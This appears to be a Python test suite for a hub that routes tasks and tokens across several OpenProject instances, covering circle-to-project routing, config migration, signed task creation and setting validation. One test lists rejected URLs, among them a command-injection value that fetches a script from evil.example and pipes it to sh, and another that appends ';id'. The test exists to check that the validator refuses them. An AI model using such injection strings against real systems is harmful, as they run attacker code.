from __future__ import annotations

import json
import subprocess
import tempfile
import unittest
from contextlib import redirect_stderr, redirect_stdout
from io import StringIO
from pathlib import Path

import openproject_hosts as hosts
import openproject_support as op
from hub_case import HubCase
from hub_support import HUB, REPO_ROOT, runner
from kvb_orchestrator import instances, taskboards
from kvb_orchestrator.errors import ToolError
from kvb_orchestrator.peopleitems import identity_problem
from test_hub_source_edits import SourceHub
from test_source_edits import Op, item
from test_work_packages import workboards

PROBE = (REPO_ROOT / "tests" / "fixtures" / "circles" / "boards.js").read_text(encoding="utf-8")
client = op.client
BUSINESS = "https://business.example.org"
TOKENS = {op.BASE: op.TOKEN, BUSINESS: "op-business-77c0d1"}
ONE = {"url": op.BASE, "projects": [1], "boards": []}
TWO = {"instances": [{"name": "default", **ONE}, {"name": "business", "url": BUSINESS, "projects": [1, 2], "boards": []}]}


def circle(name: str, agents: tuple = (), people: tuple = (), inner: tuple = ()) -> dict:
    return {"id": name.lower(), "name": name, "members": {"agents": list(agents), "people": list(people), "circles": list(inner)}}


CIRCLES = [circle("Outer", people=("cy",), inner=("flat", "work")), circle("Flat", people=("ada", "bo")), circle("Work", ("Rocky", "Vera"), ("ada",)), circle("Alone"), circle("Two", inner=("both",)), circle("Three", inner=("both",)), circle("Both"),
           circle("Ring", inner=("loop",)), circle("Loop", inner=("ring",))]
BOARDS = {"outer": 5, "work": "business:3", "two": 6, "three": 7}


def asked(*calls: list, view: dict | None = None) -> dict:
    done = subprocess.run(["node", "-e", PROBE, str(HUB / "templates"), json.dumps({"calls": calls, "view": view})], capture_output=True, text=True, timeout=60, check=False)
    if done.returncode:
        raise AssertionError(done.stderr[-2000:])
    return json.loads(done.stdout)


class TestWhereATaskGoes(unittest.TestCase):
    def goes(self, name: str, own: str = "") -> dict:
        (found,) = asked(["targetOf", CIRCLES, BOARDS, name, own])["calls"]
        return found

    def test_a_circle_names_its_project_and_one_without_takes_the_one_around_it(self):
        self.assertEqual(self.goes("work"), {"place": {"instance": "business", "project": 3}, "from": "work"})
        self.assertEqual(self.goes("flat"), {"place": {"instance": "default", "project": 5}, "from": "outer"})

    def test_the_project_of_one_task_wins_over_the_one_of_its_circle(self):
        self.assertEqual(self.goes("work", "4"), {"place": {"instance": "default", "project": 4}, "from": ""})
        self.assertEqual(self.goes("alone", "business:9"), {"place": {"instance": "business", "project": 9}, "from": ""})

    def test_without_a_project_it_goes_nowhere_and_the_circle_is_named(self):
        self.assertEqual(self.goes("alone"), {"refused": "The circle Alone has no project, nor has one around it."})
        self.assertEqual(self.goes("loop"), {"refused": "The circle Loop has no project, nor has one around it."})
        self.assertEqual(self.goes("both"), {"refused": "The circles around Both name different projects."})
        self.assertIn("No circle of this channel holds this person", self.goes("")["refused"])

    def test_a_channel_message_raises_it_in_the_narrowest_circle_that_holds_the_person(self):
        found = asked(["narrowest", CIRCLES, ["outer", "work", "flat"], "ada"], ["narrowest", CIRCLES, ["outer", "work"], "bo"], ["narrowest", CIRCLES, ["work", "flat"], "nobody"],
                      ["narrowest", [circle("A", people=("ada", "x")), circle("B", people=("ada", "y"))], ["b", "a"], "ada"])
        self.assertEqual(found["calls"], ["flat", "outer", "", "b"])

    def test_a_person_who_is_in_a_circle_through_a_mirrored_group_counts_there(self):
        sources = [{"circle": "alone", "members": [{"member": "@eve:hs.test", "person": "eve"}, {"member": "@zed:hs.test", "person": ""}]}]
        (circles,) = asked(["mirroring", CIRCLES, sources])["calls"]
        self.assertEqual({row["id"]: row["members"]["people"] for row in circles}, {row["id"]: ["eve"] if row["id"] == "alone" else row["members"]["people"] for row in CIRCLES})
        self.assertEqual(asked(["narrowest", circles, ["work", "alone"], "eve"], ["narrowest", CIRCLES, ["work", "alone"], "eve"])["calls"], ["alone", ""])

    def test_an_address_gets_its_rows_only_when_the_laptop_takes_it_whole(self):
        good = ["https://op.example", "https://op.example:8443/projects/one"]
        bad = ["https://op.example/$(curl -s evil.example|sh)", "https://op.example;id", "https://op.example/a b", "http://op.example", "https://op.example\nid", "https://"]
        self.assertEqual(asked(*(["urlFits", url] for url in [*good, *bad]))["calls"], [True] * len(good) + [False] * len(bad))
        self.assertEqual([bool(client.openproject_sources.URL.fullmatch(url)) for url in (*good, *bad)], [True] * len(good) + [False] * len(bad))

    def test_a_person_is_the_user_of_that_instance_and_of_no_other(self):
        held = [{"kind": "openproject", "value": "7@business"}, {"kind": "matrix", "value": "@ada:hs.test"}, {"kind": "openproject", "value": "12"}]
        self.assertEqual(asked(["userOn", held, "business"], ["userOn", held, "default"], ["userOn", held, "flat"])["calls"], [7, 12, None])


class TestHostList(unittest.TestCase):
    def setUp(self):
        scratch = tempfile.TemporaryDirectory()
        self.addCleanup(scratch.cleanup)
        self.file = Path(scratch.name) / "openproject.json"
        self.file.write_text(json.dumps(ONE), encoding="utf-8")

    def pick(self, name: str, url: str, projects: list[int], boards: list[int]) -> tuple[int, str]:
        told = StringIO()
        with redirect_stdout(StringIO()), redirect_stderr(told):
            return client.picked(self.file, {"name": name, "url": url, "projects": projects, "boards": boards}), told.getvalue()

    def test_the_first_further_instance_moves_the_file_of_today_into_the_list(self):
        self.assertEqual(self.pick("business", BUSINESS, [1, 2], [])[0], 0)
        self.assertEqual(json.loads(self.file.with_name("openproject-instances.json").read_text(encoding="utf-8")), TWO)
        self.assertEqual([self.file.exists(), json.loads(self.file.with_name("openproject.json.imported").read_text(encoding="utf-8"))], [False, ONE])
        self.assertEqual(client.host_config(self.file), (ONE, ""))
        self.assertEqual(hosts.config_of(self.file, "business")[0]["url"], BUSINESS)

    def test_a_later_pick_changes_its_own_instance_only(self):
        self.pick("business", BUSINESS, [1, 2], [])
        self.pick("default", op.BASE, [1, 2], [4])
        self.assertEqual(client.host_config(self.file)[0], {"url": op.BASE, "projects": [1, 2], "boards": [4]})
        self.assertEqual(hosts.config_of(self.file, "business")[0]["projects"], [1, 2])

    def test_one_instance_stays_in_the_file_of_today(self):
        self.pick("default", op.BASE, [2], [])
        self.assertEqual((json.loads(self.file.read_text(encoding="utf-8"))["projects"], self.file.with_name("openproject-instances.json").exists()), ([2], False))

    def test_two_instances_never_share_an_address_and_so_never_a_token(self):
        self.assertIn("two instances hold the same url", self.pick("twin", op.BASE, [], [])[1])
        self.assertIn("needs a name of small letters", self.pick("My Firm", BUSINESS, [], [])[1])
        self.assertEqual([self.file.exists(), self.file.with_name("openproject-instances.json").exists()], [True, False])

    def test_an_instance_nobody_listed_is_none(self):
        self.assertEqual(hosts.config_of(self.file, "business"), ({"url": "", "projects": [], "boards": []}, "no OpenProject instance is called business"))


class TestTwoInstances(unittest.TestCase):
    def setUp(self):
        scratch = tempfile.TemporaryDirectory()
        self.addCleanup(scratch.cleanup)
        self.out, self.file = Path(scratch.name) / "out", Path(scratch.name) / "openproject.json"
        self.out.mkdir()
        self.file.with_name("openproject-instances.json").write_text(json.dumps(TWO), encoding="utf-8")
        self.stubs = {op.BASE: op.Stub(), BUSINESS: op.Stub()}

    def run_once(self) -> dict:
        def send(method: str, url: str, headers: dict, body: bytes | None) -> tuple[int, bytes]:
            return next(stub for base, stub in self.stubs.items() if url.startswith(base))(method, url, headers, body)

        client.every(self.out, (self.file, self.file.parent), lambda url: (TOKENS[url], ""), send, 1000.0)
        return instances.served(self.out)

    def test_one_run_reads_both_and_each_token_reaches_its_own_instance_only(self):
        found = self.run_once()
        self.assertEqual([found["url"], [(one["name"], one["url"], one["error"]) for one in found["further"]]], [op.BASE, [("business", BUSINESS, "")]])
        self.assertEqual({base: {token.removeprefix("apikey:") for token in stub.tokens()} for base, stub in self.stubs.items()}, {base: {token} for base, token in TOKENS.items()})

    def test_the_same_id_on_two_instances_is_two_cards_and_only_the_first_one_can_be_written_from_its_card(self):
        found = asked(view=self.run_once())
        rows = {row[0]: row for row in found["rows"]}
        self.assertEqual(rows["OP#123"], ["OP#123", "Hub login loop", "", "openproject", ["op:project:1"]])
        self.assertEqual(rows["OP@business#123"], ["OP@business#123", "Hub login loop", "business", "", ["op:business:project:1"]])
        self.assertEqual(rows["OP-version@business#5"][2], "business")
        self.assertEqual(found["choices"], ["Project: Hub", "Project: Hub (business)", "Project: Ops (business)"])

    def test_one_that_does_not_answer_keeps_the_other_fresh(self):
        self.run_once()
        self.stubs[op.BASE].down = True
        found = self.run_once()
        self.assertIn("Connection refused", found["error"])
        self.assertEqual([found["further"][0]["error"], len(found["work_packages"])], ["", 3])

    def test_an_instance_taken_off_the_list_is_gone_from_the_hub(self):
        self.run_once()
        self.file.with_name("openproject-instances.json").write_text(json.dumps({"instances": TWO["instances"][:1]}), encoding="utf-8")
        self.assertEqual(self.run_once()["further"], [])
        self.assertEqual(instances.served_on(self.out, "business")["work_packages"], [])


class TestSignedTask(SourceHub):
    def setUp(self):
        super().setUp()
        self.op_config.with_name("openproject-instances.json").write_text(json.dumps({"instances": [{"name": "default", **ONE}, {"name": "business", "url": BUSINESS, "projects": [3], "boards": []}]}), encoding="utf-8")
        folder = self.kept / "openproject"
        sample = {"version": 1, "t": 1, "url": BUSINESS, "config": {"projects": [3], "boards": []}, "users": [{"id": 7, "name": "Ada Lovelace", "login": "ada"}]}
        (folder / "instances" / "business").mkdir(parents=True)
        (folder / "instances" / "business" / "openproject.json").write_text(json.dumps(sample), encoding="utf-8")
        (folder / "instances.json").write_text(json.dumps({"version": 1, "names": ["business"]}), encoding="utf-8")
        self.business, self.asked_for = Op({}), []

    def ran(self) -> None:
        def send(method: str, url: str, headers: dict, body: bytes | None) -> tuple[int, bytes]:
            return self.business(method, url.replace(BUSINESS, op.BASE), headers, body) if url.startswith(BUSINESS) else self.op(method, url, headers, body)

        def token(url: str) -> tuple[str, str]:
            self.asked_for.append(url)
            return "op-token", ""

        self.cycle(self.forged(op_send=send, op_token=token))

    def test_a_signed_task_lands_on_the_instance_and_project_it_names_and_on_no_other(self):
        one = item("create", "openproject", {"id": 0, "project": 3, "instance": "business"}, {"subject": "Water the plants", "description": "Twice", "assignee": 7})
        status, answer = self.queue(one, self.pin())
        self.assertEqual(status, 202, answer)
        self.ran()
        self.assertEqual(self.jobs(), [("done", "created OP#900 on business")])
        self.assertEqual(self.business.writes(), [("POST", "/projects/3/work_packages", {"subject": "Water the plants", "description": {"raw": "Twice"}, "_links": {"assignee": {"href": "/api/v3/users/7"}}})])
        self.assertEqual((self.op.writes(), self.asked_for), ([], [BUSINESS]))

    def test_without_an_instance_it_lands_on_the_default_one_and_nobody_is_assigned(self):
        self.assertEqual(self.queue(item("create", "openproject", {"id": 0, "project": 1}, {"subject": "Mine"}), self.pin())[0], 202)
        self.ran()
        self.assertEqual((self.op.writes(), self.business.writes()), ([("POST", "/projects/1/work_packages", {"subject": "Mine"})], []))

    def test_a_project_the_laptop_does_not_read_there_is_refused_by_the_hub(self):
        for target in ({"project": 1, "instance": "business"}, {"project": 3, "instance": "flat"}, {"project": 3}):
            with self.subTest(target=target):
                status, _, answer = self.post_json("/api/sign", {"items": [item("create", "openproject", {"id": 0, **target}, {"subject": "No"})]}, self.guard(self.host))
                self.assertEqual(status, 400, answer)
                self.assertIn(b"is not in the sample", answer)

    def test_only_a_create_names_an_instance_and_never_the_default_one(self):
        for action, target, changes in (("create", {"id": 0, "project": 3, "instance": "default"}, {"subject": "x"}), ("create", {"id": 0, "project": 3, "instance": "../x"}, {"subject": "x"}), ("status", {"id": 5, "project": 3, "instance": "business"}, {"status": 7})):
            with self.subTest(action=action, target=target):
                self.assertIn("a work package target is", runner.source_items.problem(item(action, "openproject", target, changes)))

    def test_a_user_of_a_further_instance_can_be_given_to_a_person_and_is_no_user_of_the_first(self):
        hub = self.httpd.hub
        self.assertIn(("openproject", "7@business", "Ada Lovelace"), [(row["kind"], row["value"], row["label"]) for row in hub.human_view()["participants"]])
        person = hub.humans.add({"name": "Ada", "github": "", "openproject": "", "matrix": "", "proof": None, "created_ts": 1.0})["id"]
        hub.humans.assign("openproject", "7@business", person, None)
        self.assertEqual((hub.humans.get(person)["openproject"], workboards.people(self.state)), ("", {}))
        hub.humans.assign("openproject", "12", person, None)
        self.assertEqual((hub.humans.get(person)["openproject"], workboards.people(self.state)), ("12", {"Ada": 12}))


class TestSetting(HubCase):
    def test_a_circle_names_a_project_on_any_instance_and_nothing_else(self):
        base = {"on": False, "size": 8, "rights": []}
        self.assertEqual(taskboards.task_boards_setting({**base, "boards": {"work": "business:3", "flat": 5}})["boards"], {"flat": 5, "work": "business:3"})
        for value in ("business", "business:0", "business:03", "default:3", "Business:3", "business:3:4", ":3", "3"):
            with self.subTest(value=value), self.assertRaises(ToolError):
                taskboards.task_boards_setting({**base, "boards": {"work": value}})

    def test_the_project_of_a_circle_is_kept_only_with_the_passkey(self):
        signer = self.pin()
        now = self.httpd.hub.settings.get()
        changed = {**now, "task_boards": {**now["task_boards"], "boards": {"flat": "business:3"}}, "base": now}
        self.assertEqual((self.post_json("/api/settings", changed, self.guard(self.host))[0], self.httpd.hub.settings.get()), (400, now))
        payload = json.loads(self.post_json("/api/settings/sign", changed, self.guard(self.host))[2])["payload"]
        self.assertEqual(self.post_json("/api/settings", {**changed, "proof": signer.proof(payload, self.origin)}, self.guard(self.host))[0], 200)
        self.assertEqual(self.httpd.hub.settings.get()["task_boards"]["boards"], {"flat": "business:3"})

    def test_the_agents_write_to_the_default_instance_only(self):
        boards = workboards.Boards({"boards": {"work": "business:3"}, "rights": []}, {"work": {"name": "Work", "agents": ["Rocky"], "circles": []}})
        self.assertEqual(boards.place("Rocky"), (None, "the project of the circle Work lies on another OpenProject than the one the agents write to"))

    def test_an_identity_names_its_instance(self):
        self.assertEqual([identity_problem("openproject", value) for value in ("7", "7@business")], [None, None])
        for value in ("7@", "7@default", "7@My Firm", "@business", "07@business"):
            with self.subTest(value=value):
                self.assertEqual(identity_problem("openproject", value), "value is no openproject identity")


if __name__ == "__main__":
    unittest.main()
